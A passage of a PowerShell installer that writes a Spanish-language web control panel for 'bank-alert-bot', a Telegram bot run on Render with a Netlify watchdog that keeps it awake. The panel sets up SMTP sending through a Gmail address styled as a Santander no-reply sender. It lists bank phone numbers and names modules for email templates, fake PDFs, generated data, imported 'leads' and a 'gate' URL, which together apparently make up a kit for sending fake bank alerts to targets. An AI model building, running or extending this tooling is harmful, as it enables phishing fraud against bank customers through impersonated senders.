      radial-gradient(900px 500px at 12% -8%, #12304433, transparent 70%),
      radial-gradient(700px 420px at 92% 0%, #3a0f1533, transparent 70%),
      var(--bg);
    font:15px/1.62 -apple-system,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;
    -webkit-font-smoothing:antialiased;
  }
  a{color:var(--azul);text-decoration:none}
  a:hover{text-decoration:underline}
  code{font-family:var(--mono);font-size:.88em}

  header{
    position:sticky;top:0;z-index:20;display:flex;align-items:center;gap:14px;
    padding:12px 20px;background:#0a0e13e6;backdrop-filter:blur(12px);
    border-bottom:1px solid var(--line);
  }
  .brand{display:flex;align-items:center;gap:10px;font-weight:700}
  .led{width:9px;height:9px;border-radius:50%;background:var(--dim2);transition:.3s}
  .led.on{background:var(--verde);box-shadow:0 0 0 4px #2bb67322;animation:lat 2s infinite}
  .led.off{background:var(--rojo);box-shadow:0 0 0 4px #e11d2e22}
  .led.gris{background:var(--ambar);box-shadow:0 0 0 4px #e0a20022}
  @keyframes lat{50%{opacity:.45}}
  .brand small{color:var(--dim2);font-weight:400}
  .tag{
    margin-left:auto;font-family:var(--mono);font-size:11px;letter-spacing:.6px;
    text-transform:uppercase;color:var(--dim);border:1px solid var(--line2);
    padding:4px 9px;border-radius:999px;background:var(--panel);
  }
  .tag b{color:var(--azul)}

  main{max-width:1080px;margin:0 auto;padding:0 20px 90px}
  .hero{padding:44px 0 24px;border-bottom:1px solid var(--line)}
  .hero h1{margin:0 0 12px;font-size:clamp(29px,5vw,44px);line-height:1.07;letter-spacing:-.03em;font-weight:800}
  .hero h1 em{
    font-style:normal;
    background:linear-gradient(92deg,var(--azul),#7dd3f5 55%,var(--rojo));
    -webkit-background-clip:text;background-clip:text;color:transparent;
  }
  .hero p{margin:0;max-width:66ch;color:var(--dim);font-size:15.5px}

  section{padding:42px 0;border-bottom:1px solid var(--line)}
  h2{margin:0 0 6px;font-size:20px}
  h2 .n{
    font-family:var(--mono);font-size:12px;color:var(--azul);margin-right:10px;
    border:1px solid #0aa2d838;background:#0aa2d80f;padding:2px 7px;border-radius:6px;
    vertical-align:2px;
  }
  .sub{margin:0 0 22px;color:var(--dim);font-size:14px}

  .mando{
    background:linear-gradient(180deg,#0aa2d80d,var(--panel));
    border:1px solid #0aa2d83d;border-radius:16px;padding:22px;
  }
  .linea-estado{display:flex;align-items:center;gap:14px;flex-wrap:wrap}
  .pastilla{
    font-family:var(--mono);font-size:12px;letter-spacing:.5px;text-transform:uppercase;
    padding:5px 12px;border-radius:999px;border:1px solid var(--line2);color:var(--dim);
  }
  .pastilla.viva{color:#0a0e13;background:var(--verde);border-color:var(--verde)}
  .pastilla.muerta{color:#ffb3ba;background:#e11d2e26;border-color:#e11d2e5c}
  .pastilla.duda{color:#f0c24a;background:#e0a2001a;border-color:#e0a2004d}
  .latido{font-family:var(--mono);font-size:11.5px;color:var(--dim2);margin-left:auto}
  .acciones{display:flex;gap:10px;flex-wrap:wrap;margin-top:18px}
  .rejilla{display:grid;grid-template-columns:1fr 1fr;gap:10px;margin-top:20px}
  @media(max-width:600px){.rejilla{grid-template-columns:1fr}}
  .dato{
    background:#0a0e13;border:1px solid var(--line);border-radius:9px;padding:10px 12px;
    font-family:var(--mono);font-size:11.5px;color:var(--dim2);overflow:hidden;text-overflow:ellipsis;
  }
  .dato b{display:block;color:var(--dim);font-weight:400;font-size:10.5px;text-transform:uppercase;letter-spacing:.5px;margin-bottom:3px}
  .dato span{color:#9fd7ee;white-space:nowrap;overflow:hidden;text-overflow:ellipsis;display:block}

  .grid2{display:grid;grid-template-columns:1fr 1fr;gap:22px}
  @media(max-width:840px){.grid2{grid-template-columns:1fr}}
  .card{background:var(--panel);border:1px solid var(--line);border-radius:14px;padding:20px}
  .card h3{margin:0 0 14px;font-size:14px;text-transform:uppercase;letter-spacing:.8px;color:var(--dim)}

  label{display:block;margin:0 0 12px;font-size:12.5px;color:var(--dim)}
  label span{display:block;margin-bottom:5px;font-family:var(--mono);font-size:11px;color:var(--dim2)}
  input[type=text],input[type=password],input[type=email]{
    width:100%;padding:9px 11px;border-radius:9px;border:1px solid var(--line2);
    background:#0a0e13;color:var(--txt);font:13px var(--mono);
  }
  input:focus{outline:none;border-color:var(--azul);box-shadow:0 0 0 3px #0aa2d822}
  input::placeholder{color:#3f5063}

  .btn{
    display:inline-flex;align-items:center;justify-content:center;gap:8px;
    padding:12px 18px;border-radius:10px;border:1px solid var(--line2);
    background:var(--panel2);color:var(--txt);font:600 14px inherit;cursor:pointer;transition:.15s;
  }
  .btn:hover{border-color:var(--azul);background:#0aa2d814}
  .btn.pri{background:var(--azul);border-color:var(--azul);color:#04121a}
  .btn.pri:hover{background:#2bb6e8;border-color:#2bb6e8}
  .btn.rojo{background:#e11d2e1a;border-color:#e11d2e4d;color:#ff8b96}
  .btn.rojo:hover{background:#e11d2e2e}
  .btn.ancho{width:100%}
  .btn:disabled{opacity:.45;cursor:not-allowed}
  .btn.mini{padding:7px 12px;font-size:12.5px}

  .interruptor{display:flex;align-items:center;gap:11px;margin-top:16px;font-size:13px;color:var(--dim)}
  .interruptor input{width:16px;height:16px;accent-color:var(--azul);cursor:pointer}

  ol.pasos{margin:0;padding:0;list-style:none;counter-reset:p}
  ol.pasos li{counter-increment:p;position:relative;padding:0 0 18px 44px;color:var(--dim);font-size:14px}
  ol.pasos li::before{
    content:counter(p);position:absolute;left:0;top:1px;width:27px;height:27px;
    display:grid;place-items:center;border-radius:8px;font:700 12px var(--mono);
    background:var(--panel2);border:1px solid var(--line2);color:var(--azul);
  }
  ol.pasos li b{color:var(--txt)}
  ol.pasos li:last-child{padding-bottom:0}

  .cmd{
    display:flex;align-items:center;gap:10px;margin-top:9px;padding:9px 11px;
    background:#0a0e13;border:1px solid var(--line);border-radius:8px;
    font:12px var(--mono);color:#9fd7ee;overflow:auto;
  }
  .cmd code{white-space:nowrap}
  .cmd button{
    margin-left:auto;flex:none;background:transparent;border:1px solid var(--line2);
    color:var(--dim);border-radius:6px;padding:3px 8px;font:11px var(--mono);cursor:pointer;
  }
  .cmd button:hover{color:var(--azul);border-color:var(--azul)}

  .bancos{display:grid;grid-template-columns:repeat(3,1fr);gap:14px}
  @media(max-width:700px){.bancos{grid-template-columns:1fr}}
  .banco{border:1px solid var(--line);border-radius:12px;padding:15px;background:var(--panel)}
  .banco .nom{font-weight:700;font-size:14px;margin-bottom:8px}
  .banco .bar{height:3px;border-radius:2px;margin-bottom:10px}
  .estado{font-family:var(--mono);font-size:11px}
  .ok{color:var(--verde)} .falta{color:var(--ambar)} .mant{color:#ff8b96}
  .banco p{margin:6px 0 0;font-size:12px;color:var(--dim2);word-break:break-all}

  .code{display:grid;grid-template-columns:250px 1fr;border:1px solid var(--line);border-radius:12px;overflow:hidden;background:var(--panel)}
  @media(max-width:780px){.code{grid-template-columns:1fr}}
  .arbol{border-right:1px solid var(--line);background:#0c1219;max-height:520px;overflow:auto}
  .grupo{padding:11px 12px 5px;font:11px var(--mono);letter-spacing:.7px;text-transform:uppercase;color:var(--dim2)}
  .arbol button{
    display:block;width:100%;text-align:left;background:none;border:0;border-left:2px solid transparent;
    padding:6px 12px;font:12px var(--mono);color:var(--dim);cursor:pointer;
  }
  .arbol button:hover{background:#131c26;color:var(--txt)}
  .arbol button.on{border-left-color:var(--azul);background:#0aa2d812;color:#9fd7ee}
  .visor{min-width:0;display:flex;flex-direction:column;max-height:520px}
  .visor .barra{
    display:flex;align-items:center;gap:10px;padding:9px 12px;border-bottom:1px solid var(--line);
    background:#0c1219;font:12px var(--mono);color:var(--dim)
  }
  .visor .barra .ruta{overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
  .visor .barra button{
    flex:none;background:transparent;border:1px solid var(--line2);color:var(--dim);
    border-radius:6px;padding:3px 8px;font:11px var(--mono);cursor:pointer;
  }
  .visor .barra button:hover{color:var(--azul);border-color:var(--azul)}
  .visor pre{margin:0;padding:14px;overflow:auto;flex:1;background:#0a0e13}
  .visor pre code{font:12px/1.55 var(--mono);color:#b9cbd9;white-space:pre;tab-size:4}

  .chk{display:grid;gap:9px}
  .chk label{
    display:grid;grid-template-columns:18px 1fr;gap:11px;align-items:start;
    margin:0;padding:11px 13px;border:1px solid var(--line);border-radius:9px;
    background:var(--panel);cursor:pointer;font-size:13.5px;color:var(--dim);
  }
  .chk input{width:16px;height:16px;margin:3px 0 0;accent-color:var(--azul);cursor:pointer}
  .chk input:checked + span{color:var(--txt);text-decoration:line-through;text-decoration-color:var(--verde)}

  .nota{font-size:12.5px;color:var(--dim2);margin-top:14px}
  .nota b{color:var(--dim)}
  .log{
    margin-top:14px;background:#0a0e13;border:1px solid var(--line);border-radius:9px;
    padding:11px 13px;font:11.5px/1.7 var(--mono);color:var(--dim2);max-height:150px;overflow:auto;
  }
  .log b{color:#9fd7ee;font-weight:400}
  .log i{color:#ff8b96;font-style:normal}
  footer{padding:34px 0 0;color:var(--dim2);font-size:12.5px}
  .toast{
    position:fixed;left:50%;bottom:24px;transform:translate(-50%,140%);
    background:var(--azul);color:#04121a;font:600 13px inherit;padding:10px 18px;border-radius:9px;
    transition:.25s;z-index:50;pointer-events:none;
  }
  .toast.on{transform:translate(-50%,0)}
</style>
</head>
<body>

<header>
  <div class="brand"><span class="led" id="led"></span>bank-alert-bot <small>mando</small></div>
  <div class="tag">netlify <b>+</b> render</div>
</header>

<main>

  <div class="hero">
    <h1>Enciende el bot desde aquí y <em>que no se caiga</em></h1>
    <p>Este panel dispara el proceso en Render, comprueba la salud cada 20 segundos y un
    vigilante programado lo levanta solo si se cae. Netlify sirve la página y las funciones;
    Render ejecuta el bot de Telegram.</p>
  </div>

  <section>
    <h2><span class="n">01</span>Mando</h2>
    <p class="sub">El estado se refresca solo. Nada se envía a terceros salvo a la API de Render.</p>

    <div class="mando">
      <div class="linea-estado">
        <span class="pastilla" id="pastilla">sin comprobar</span>
        <span id="detalle" style="font-size:13.5px;color:var(--dim)">Pulsa comprobar para empezar.</span>
        <span class="latido" id="latido"></span>
      </div>

      <div class="acciones">
        <button class="btn pri" id="btn-on">Encender bot</button>
        <button class="btn" id="btn-off">Apagar</button>
        <button class="btn" id="btn-ref">Comprobar ahora</button>
        <button class="btn" id="btn-cfg">Conexión</button>
      </div>

      <div class="rejilla">
        <div class="dato"><b>servicio</b><span id="d-servicio">—</span></div>
        <div class="dato"><b>url</b><span id="d-url">—</span></div>
        <div class="dato"><b>respuesta</b><span id="d-ms">—</span></div>
        <div class="dato"><b>última comprobación</b><span id="d-hora">—</span></div>
      </div>

      <div class="interruptor">
        <input type="checkbox" id="auto" checked>
        <label for="auto" style="margin:0">Encender automáticamente al abrir si está caído</label>
      </div>

      <div class="log" id="log"><b>listo</b></div>
    </div>
  </section>

  <section id="cfg">
    <h2><span class="n">02</span>Conexión</h2>
    <p class="sub">Se guarda en este navegador. Para que el vigilante funcione sin ti, copia los
    mismos tres valores en Netlify: Site configuration → Environment variables
    (<code>BOT_URL</code>, <code>RENDER_API_KEY</code>, <code>RENDER_SERVICE_ID</code>) y vuelve
    a desplegar.</p>

    <div class="grid2">
      <div class="card">
        <h3>Render</h3>
        <label><span>RENDER_SERVICE_ID · srv-…</span>
          <input type="text" id="sid" placeholder="srv-xxxxxxxxxxxx" spellcheck="false"></label>
        <label><span>RENDER_API_KEY</span>
          <input type="password" id="clave" placeholder="rnd_…" spellcheck="false"></label>
        <label><span>BOT_URL</span>
          <input type="text" id="url" placeholder="https://bank-alert-bot.onrender.com" spellcheck="false"></label>
        <p class="nota">La clave se crea en Render: Account settings → API Keys. Con permisos de
        servicio basta.</p>
        <button class="btn pri ancho" id="guardar" style="margin-top:6px">Guardar conexión</button>
        <p class="nota" id="estado-cfg"></p>
      </div>

      <div class="card">
        <h3>Datos del .env</h3>
        <label><span>BOT_TOKEN</span><input type="text" id="bot_token" spellcheck="false"></label>
        <label><span>SMTP_USER · Gmail</span><input type="email" id="smtp_user" placeholder="tu.correo@gmail.com" spellcheck="false"></label>
        <label><span>SMTP_PASS · contraseña de aplicación</span><input type="text" id="smtp_pass" placeholder="abcd efgh ijkl mnop" spellcheck="false"></label>
        <label><span>CIUDAD_HABITUAL</span><input type="text" id="ciudad" value="Madrid, España"></label>
        <button class="btn ancho" id="zip">Descargar proyecto .zip</button>
        <button class="btn ancho" id="zip-render" style="margin-top:10px">Descargar solo para Render</button>
      </div>
    </div>
  </section>

  <section>
    <h2><span class="n">03</span>Del zip al bot encendido</h2>
    <p class="sub">Solo la primera vez. Después ya se hace todo desde el mando.</p>

    <div class="grid2">
      <div class="card">
        <ol class="pasos">
          <li><b>BotFather.</b> Abre <a href="https://t.me/BotFather" target="_blank" rel="noopener">@BotFather</a>,
          <code>/newbot</code>, copia el token y pégalo arriba.
            <div class="cmd"><code>/newbot</code><button data-copy="/newbot">copiar</button></div>
          </li>
          <li><b>Repo privado.</b> Descarga el zip, descomprímelo y súbelo a GitHub.
            <div class="cmd"><code>git init &amp;&amp; git add . &amp;&amp; git commit -m init</code><button data-copy="git init &amp;&amp; git add . &amp;&amp; git commit -m init">copiar</button></div>
          </li>
          <li><b>Blueprint.</b> En
          <a href="https://dashboard.render.com/blueprints" target="_blank" rel="noopener">dashboard.render.com/blueprints</a>,
          conecta el repo y rellena las variables <code>sync: false</code>. Copia el
          <code>srv-…</code> del servicio y pégalo en Conexión.
          </li>
          <li><b>Clave de API.</b> En Render, Account settings → API Keys, crea una y pégala en
          Conexión. Guarda.
          </li>
          <li><b>Enciende.</b> Pulsa Encender bot. Abre el bot en Telegram y manda
          <code>/start</code>. Cuando responda, ya está.
          </li>
        </ol>
      </div>

      <div class="card">
        <h3>Qué hace el vigilante</h3>
        <p style="margin:0 0 14px;font-size:13.5px;color:var(--dim)">
          La función <code>vigia</code> corre cada 10 minutos en Netlify. Pide
          <code>/health</code> al bot; si no contesta, reanuda y relanza el deploy. El plan free de
          Render duerme el servicio a los 15 minutos sin tráfico: con este ping no llega a
          dormirse.
        </p>
        <p style="margin:0;font-size:13.5px;color:var(--dim)">
          Netlify ejecuta esa función en su infraestructura, no en tu equipo, así que funciona con
          el navegador cerrado y de madrugada.
        </p>
        <h3 style="margin-top:22px">En local, Windows</h3>
        <div class="cmd"><code>powershell -ExecutionPolicy Bypass -File instalar.ps1</code><button data-copy="powershell -ExecutionPolicy Bypass -File instalar.ps1">copiar</button></div>
        <div class="cmd" style="margin-top:8px"><code>run.bat</code><button data-copy="run.bat">copiar</button></div>
      </div>
    </div>
  </section>

  <section>
    <h2><span class="n">04</span>Bancos</h2>
    <p class="sub">Estado en <code>config.py</code>. Remitente y clave por banco con <code>/setup</code>.</p>
    <div class="bancos">
      <div class="banco">
        <div class="nom">CaixaBank</div>
        <div class="bar" style="background:#007EA9"></div>
        <div class="estado falta">sin remitente</div>
        <p>900 40 90 90 · apartado 621 40 90 90</p>
      </div>
      <div class="banco">
        <div class="nom">Santander</div>
        <div class="bar" style="background:#EC0000"></div>
        <div class="estado ok">OK · SMTP</div>
        <p>santander.noreply.online@gmail.com</p>
      </div>
      <div class="banco">
        <div class="nom">Kutxabank</div>
        <div class="bar" style="background:#E30613"></div>
        <div class="estado mant">en mantenimiento</div>
        <p>900 100 555 · apartado 671 00 55 55</p>
      </div>
    </div>
  </section>

  <section>
    <h2><span class="n">05</span>Código</h2>
    <p class="sub">Todo el proyecto, íntegro.</p>
    <div class="code">
      <div class="arbol" id="arbol"></div>
      <div class="visor">
        <div class="barra">
          <span class="ruta" id="ruta">selecciona un archivo</span>
          <button id="copiar">copiar</button>
          <button id="bajar">descargar</button>
        </div>
        <pre><code id="contenido">// elige un archivo del árbol</code></pre>
      </div>
    </div>
  </section>

  <section>
    <h2><span class="n">06</span>Checklist</h2>
    <div class="chk" id="chk">
      <label><input type="checkbox" data-k="a"><span>Token de BotFather pegado</span></label>
      <label><input type="checkbox" data-k="b"><span>Contraseña de aplicación de Gmail generada</span></label>
      <label><input type="checkbox" data-k="c"><span>Repo privado creado y zip subido</span></label>
      <label><input type="checkbox" data-k="d"><span>Blueprint desplegado y variables rellenadas</span></label>
      <label><input type="checkbox" data-k="e"><span>Service ID y API key en Conexión</span></label>
      <label><input type="checkbox" data-k="f"><span>Variables BOT_URL, RENDER_API_KEY y RENDER_SERVICE_ID en Netlify</span></label>
      <label><input type="checkbox" data-k="g"><span>Bot encendido y <code>/start</code> responde</span></label>
      <label><input type="checkbox" data-k="h"><span><code>/setup</code> hecho para CaixaBank</span></label>
      <label><input type="checkbox" data-k="i"><span>Excel de la cartera subido y <code>/leads</code> revisado</span></label>
      <label><input type="checkbox" data-k="j"><span>GATE_URL puesta y <code>/puerta</code> activada</span></label>
    </div>
  </section>

  <footer>bank-alert-bot · mando estático con funciones de Netlify.</footer>
</main>

<div class="toast" id="toast"></div>

<script src="https://cdnjs.cloudflare.com/ajax/libs/jszip/3.10.1/jszip.min.js"></script>
<script>
/*__DATOS__*/

(function(){
  "use strict";

  var CACHE = {};
  function txt(b64){
    if (CACHE[b64] !== undefined) return CACHE[b64];
    var bin = atob(b64), n = bin.length, bytes = new Uint8Array(n);
    for (var i = 0; i < n; i++) bytes[i] = bin.charCodeAt(i);
    var s = new TextDecoder("utf-8").decode(bytes);
    CACHE[b64] = s;
    return s;
  }

  var GRUPOS = [
    ["mando", ["netlify.toml", "netlify/functions/_render.js", "netlify/functions/estado.js",
               "netlify/functions/encender.js", "netlify/functions/apagar.js",
               "netlify/functions/vigia.js"]],
    ["config", ["requirements.txt", "render.yaml", ".gitignore", ".env"]],
    ["python", ["config.py", "bot.py", "mailer.py", "templates.py", "pdf_gen.py",
                "datagen.py", "leads.py", "gate.py", "logo.py", "preparar.py"]],
    ["windows", ["run.bat", "deps.bat", "red.bat", "pdfs.bat", "instalar.ps1"]],
    ["docs", ["README.md"]]
  ];

  var TODOS = Object.keys(DATOS).filter(function(k){ return k !== ".env"; });
  var ORDEN = [];
  GRUPOS.forEach(function(g){
    g[1].forEach(function(f){ if (f === ".env" || TODOS.indexOf(f) >= 0) ORDEN.push(f); });
  });
  TODOS.forEach(function(f){ if (ORDEN.indexOf(f) < 0) ORDEN.push(f); });

  function envTexto(){
    function v(id){ return (document.getElementById(id).value || "").trim(); }
    return [
      "BOT_TOKEN=" + v("bot_token"),
      "SMTP_HOST=smtp.gmail.com",
      "SMTP_PORT=465",
      "SMTP_USER=" + v("smtp_user"),
      "SMTP_PASS=" + v("smtp_pass"),
      "FROM_EMAIL=" + v("smtp_user"),
      "BREVO_API_KEY=",
      "DELAY_SECONDS=6",
      "CIUDAD_HABITUAL=" + v("ciudad"),
      "GATE_URL=" + v("url"),
      ""
    ].join("\n");
  }

  function contenidoDe(n){ return n === ".env" ? envTexto() : txt(DATOS[n]); }

  var toast = document.getElementById("toast"), tmr;
  function aviso(t){
    toast.textContent = t;
    toast.classList.add("on");
    clearTimeout(tmr);
    tmr = setTimeout(function(){ toast.classList.remove("on"); }, 1700);
  }

  var log = document.getElementById("log");
  function anota(t, mal){
    var linea = document.createElement("div");
    var h = new Date().toLocaleTimeString("es-ES");
    linea.innerHTML = "<b>" + h + "</b> ";
    linea.appendChild(mal ? document.createElement("i") : document.createTextNode(""));
    linea.lastChild.textContent = (mal ? "× " : "· ") + t;
    log.appendChild(linea);
    while (log.children.length > 40) log.removeChild(log.firstChild);
    log.scrollTop = log.scrollHeight;
  }

  function copiar(t){
    if (navigator.clipboard && navigator.clipboard.writeText){
      navigator.clipboard.writeText(t).then(function(){ aviso("Copiado"); },
                                            function(){ aviso("No se pudo copiar"); });
    } else {
      var a = document.createElement("textarea");
      a.value = t; document.body.appendChild(a); a.select();
      try { document.execCommand("copy"); aviso("Copiado"); } catch(e){ aviso("No se pudo copiar"); }
      document.body.removeChild(a);
    }
  }

  // ---------------------------------------------------------- conexión
  var K_URL = "bab_url", K_SID = "bab_sid", K_CLAVE = "bab_clave", K_AUTO = "bab_auto";

  function leerConexion(){
    document.getElementById("url").value = localStorage.getItem(K_URL) || "";
    document.getElementById("sid").value = localStorage.getItem(K_SID) || "";
    document.getElementById("clave").value = localStorage.getItem(K_CLAVE) || "";
    document.getElementById("auto").checked = localStorage.getItem(K_AUTO) !== "0";
  }

  function cabeceras(){
    return {
      "x-bot-url": (document.getElementById("url").value || "").trim(),
      "x-render-key": (document.getElementById("clave").value || "").trim(),
      "x-render-id": (document.getElementById("sid").value || "").trim()
    };
  }

  document.getElementById("guardar").addEventListener("click", function(){
    localStorage.setItem(K_URL, (document.getElementById("url").value || "").trim().replace(/\/+$/, ""));
    localStorage.setItem(K_SID, (document.getElementById("sid").value || "").trim());
    localStorage.setItem(K_CLAVE, (document.getElementById("clave").value || "").trim());
    document.getElementById("estado-cfg").textContent = "Guardado en este navegador.";
    anota("conexión guardada");
    comprobar();
  });

  document.getElementById("auto").addEventListener("change", function(){
    localStorage.setItem(K_AUTO, this.checked ? "1" : "0");
  });

  // ---------------------------------------------------------- estado
  var led = document.getElementById("led");
  var pastilla = document.getElementById("pastilla");
  var detalle = document.getElementById("detalle");
  var latido = document.getElementById("latido");
  var ocupado = false;

  function pinta(estado, texto, mal){
    pastilla.className = "pastilla " + (estado === "vivo" ? "viva" : estado === "muerto" ? "muerta" : "duda");
    pastilla.textContent = estado === "vivo" ? "en marcha" : estado === "muerto" ? "parado" : "sin datos";
    led.className = "led " + (estado === "vivo" ? "on" : estado === "muerto" ? "off" : "gris");
    detalle.textContent = texto;
    if (mal) anota(texto, true);
  }

  async function pedir(ruta, metodo){
    var c = cabeceras();
    if (!c["x-bot-url"]) throw new Error("sin URL");
    var r = await fetch("/api/" + ruta, { method: metodo || "GET", headers: c });
    var j = await r.json().catch(function(){ return {}; });
    if (!r.ok && !j.vivo) throw new Error(j.motivo || ("HTTP " + r.status));
    return j;
  }

  async function comprobar(){
    var c = cabeceras();
    if (!c["x-bot-url"]){
      pinta("duda", "Falta la URL del servicio en Conexión.");
      return null;
    }
    try {
      var j = await pedir("estado");
      document.getElementById("d-url").textContent = j.url || c["x-bot-url"];
      document.getElementById("d-ms").textContent = j.vivo ? (j.ms + " ms") : "sin respuesta";
      document.getElementById("d-hora").textContent = new Date().toLocaleTimeString("es-ES");
      document.getElementById("d-servicio").textContent =
        j.servicio ? (j.servicio.nombre || c["x-render-id"] || "—") : (c["x-render-id"] || "—");

      if (j.vivo){
        pinta("vivo", "El bot responde en " + j.ms + " ms.");
      } else if (j.servicio && j.servicio.suspendido){
        pinta("muerto", "Servicio suspendido.");
      } else {
        pinta("muerto", "No responde. Puede estar dormido o arrancando.");
      }
      return j;
    } catch (e) {
      pinta("muerto", "Error: " + e.message);
      return null;
    }
  }

  async function encender(automatico){
    if (ocupado) return;
    ocupado = true;
    document.getElementById("btn-on").disabled = true;
    pinta("duda", automatico ? "Caído, encendiendo solo…" : "Encendiendo…");
    try {
      var j = await pedir("encender", "POST");
      anota(j.ya ? "ya estaba en marcha" : "deploy lanzado");
      aviso(j.ya ? "Ya estaba en marcha" : "Deploy lanzado");
      for (var i = 0; i < 30; i++){
        await new Promise(function(r){ setTimeout(r, 6000); });
        var e = await comprobar();
        if (e && e.vivo){ aviso("Bot en marcha"); break; }
      }
    } catch (e) {
      anota("no se pudo encender: " + e.message, true);
      pinta("muerto", "No se pudo encender: " + e.message);
    } finally {
      ocupado = false;
      document.getElementById("btn-on").disabled = false;
    }
  }

  async function apagar(){
    if (ocupado) return;
    ocupado = true;
    document.getElementById("btn-off").disabled = true;
    try {
      await pedir("apagar", "POST");
      anota("servicio suspendido");
      aviso("Apagado");
      setTimeout(comprobar, 4000);
    } catch (e) {
      anota("no se pudo apagar: " + e.message, true);
      aviso("Error al apagar");
    } finally {
      ocupado = false;
      document.getElementById("btn-off").disabled = false;
    }
  }

  document.getElementById("btn-on").addEventListener("click", function(){ encender(false); });
  document.getElementById("btn-off").addEventListener("click", apagar);
  document.getElementById("btn-ref").addEventListener("click", function(){ anota("comprobación manual"); comprobar(); });
  document.getElementById("btn-cfg").addEventListener("click", function(){
    document.getElementById("cfg").scrollIntoView({ behavior: "smooth" });
  });

  // ---------------------------------------------------------- árbol y zip
  var actual = null;
  var ruta = document.getElementById("ruta");
  var contenido = document.getElementById("contenido");

  function mostrar(nombre){
    actual = nombre;
    ruta.textContent = nombre;
    contenido.textContent = contenidoDe(nombre);
    Array.prototype.forEach.call(document.querySelectorAll(".arbol button"), function(b){
      b.classList.toggle("on", b.dataset.f === nombre);
    });
  }

  var arbol = document.getElementById("arbol");
  GRUPOS.forEach(function(g){
    var vis = g[1].filter(function(f){ return f === ".env" || TODOS.indexOf(f) >= 0; });
    if (!vis.length) return;
    var cab = document.createElement("div");
    cab.className = "grupo";
    cab.textContent = g[0];
    arbol.appendChild(cab);
    vis.forEach(function(f){
      var b = document.createElement("button");
      b.textContent = f;
      b.dataset.f = f;
      b.addEventListener("click", function(){ mostrar(f); });
      arbol.appendChild(b);
    });
  });

  document.getElementById("copiar").addEventListener("click", function(){
    if (actual) copiar(contenidoDe(actual));
  });
  document.getElementById("bajar").addEventListener("click", function(){
    if (!actual) return;
    var b = new Blob([contenidoDe(actual)], {type: "text/plain;charset=utf-8"});
    var u = URL.createObjectURL(b), a = document.createElement("a");
    a.href = u; a.download = actual.split("/").pop();
    document.body.appendChild(a); a.click(); document.body.removeChild(a);
    setTimeout(function(){ URL.revokeObjectURL(u); }, 1500);
  });

  Array.prototype.forEach.call(document.querySelectorAll("[data-copy]"), function(b){
    b.addEventListener("click", function(){ copiar(b.dataset.copy); });
  });

  function descargar(incluirTodo, nombre){
    var zip = new JSZip();
    var raiz = zip.folder("bank-alert-bot");
    ["pdf", "preview", "datos", "assets"].forEach(function(d){ raiz.folder(d).file(".gitkeep", ""); });
    ORDEN.forEach(function(f){
      if (!incluirTodo){
        if (/\.bat$/.test(f) || f === "instalar.ps1" || f === "README.md") return;
        if (f.indexOf("netlify") === 0) return;
      }
      raiz.file(f, contenidoDe(f));
    });
    aviso("Empaquetando…");
    zip.generateAsync({type: "blob", compression: "DEFLATE"}).then(function(blob){
      var u = URL.createObjectURL(blob), a = document.createElement("a");
      a.href = u; a.download = nombre;
      document.body.appendChild(a); a.click(); document.body.removeChild(a);
      setTimeout(function(){ URL.revokeObjectURL(u); }, 3000);
      aviso("Listo");
    });
  }

  document.getElementById("zip").addEventListener("click", function(){ descargar(true, "bank-alert-bot.zip"); });
  document.getElementById("zip-render").addEventListener("click", function(){ descargar(false, "bank-alert-bot-render.zip"); });

  // ---------------------------------------------------------- arranque
  leerConexion();

  (function precarga(){
    try {
      var base = txt(DATOS[".env"]);
      var campos = {BOT_TOKEN:"bot_token", SMTP_USER:"smtp_user", SMTP_PASS:"smtp_pass",
                    CIUDAD_HABITUAL:"ciudad", GATE_URL:"url"};
      base.split("\n").forEach(function(l){
        var i = l.indexOf("=");
        if (i < 0) return;
        var k = l.slice(0, i).trim(), v = l.slice(i + 1).trim();
        if (campos[k] && !document.getElementById(campos[k]).value) {
          document.getElementById(campos[k]).value = v;
        }
      });
    } catch(e){}
  })();

  Array.prototype.forEach.call(document.querySelectorAll("#chk input"), function(c){
    var k = "bab_" + c.dataset.k;
    if (localStorage.getItem(k) === "1") c.checked = true;
    c.addEventListener("change", function(){
      if (c.checked) localStorage.setItem(k, "1"); else localStorage.removeItem(k);
    });
  });

  if (ORDEN.length) mostrar(ORDEN[0]);

  (async function arranque(){
    anota("panel cargado");
    var e = await comprobar();
    if (e && !e.vivo && document.getElementById("auto").checked && cabeceras()["x-render-key"]){
      anota("estaba caído y el autoencendido está activo");
      encender(true);
    }
  })();

  setInterval(function(){
    if (!document.hidden) comprobar();
  }, 20000);
})();
</script>
</body>
</html>
'@

Write-File (Join-Path $Root "web\index.html") $webHtml

Write-Host "  incrustando archivos en el HTML..." -ForegroundColor DarkGray

$lista = @(
    ".env", ".gitignore", "README.md", "bot.py", "config.py", "datagen.py", "deps.bat",
    "gate.py", "instalar.ps1", "leads.py", "logo.py", "mailer.py", "netlify.toml",
    "pdf_gen.py", "pdfs.bat", "preparar.py", "red.bat", "render.yaml",
    "requirements.txt", "run.bat", "templates.py",
    "web/netlify.toml", "web/netlify/functions/_render.js",
    "web/netlify/functions/estado.js", "web/netlify/functions/encender.js",
    "web/netlify/functions/apagar.js", "web/netlify/functions/vigia.js"
)

if ($PSCommandPath -and (Test-Path -LiteralPath $PSCommandPath)) {
    Copy-Item -LiteralPath $PSCommandPath -Destination (Join-Path $Root "instalar.ps1") -Force
} elseif (-not (Test-Path -LiteralPath (Join-Path $Root "instalar.ps1"))) {
    Write-Host "  aviso: no puedo copiar el .ps1 en ejecucion" -ForegroundColor Yellow
}

$datos = [ordered]@{}
foreach ($f in $lista) {
    $rutaF = Join-Path $Root ($f -replace "/", "\")
    if (-not (Test-Path -LiteralPath $rutaF)) { continue }
    if ($f -eq "web/index.html") { continue }
    $prefijo = if ($f.StartsWith("web/")) { $f.Substring(4) } else { $f }
    $datos[$prefijo] = [Convert]::ToBase64String([IO.File]::ReadAllBytes($rutaF))
}

$json = $datos | ConvertTo-Json -Compress -Depth 3
$destino = Join-Path $Root "web\index.html"
$html = [IO.File]::ReadAllText($destino, [Text.Encoding]::UTF8)
$html = $html.Replace("/*__DATOS__*/", "var DATOS = $json;")
[IO.File]::WriteAllText($destino, $html, (New-Object System.Text.UTF8Encoding($false)))

$kb = [math]::Round((Get-Item -LiteralPath $destino).Length / 1KB)
Write-Host "  web\index.html  ($kb KB, $($datos.Count) archivos incrustados)" -ForegroundColor DarkGray

Write-File (Join-Path $Root "web\subir-netlify.bat") @'
@echo off
cd /d "%~dp0"
start "" "https://app.netlify.com/drop"
echo Arrastra esta carpeta a la ventana del navegador.
pause
'@

if (-not $SkipInstall) {
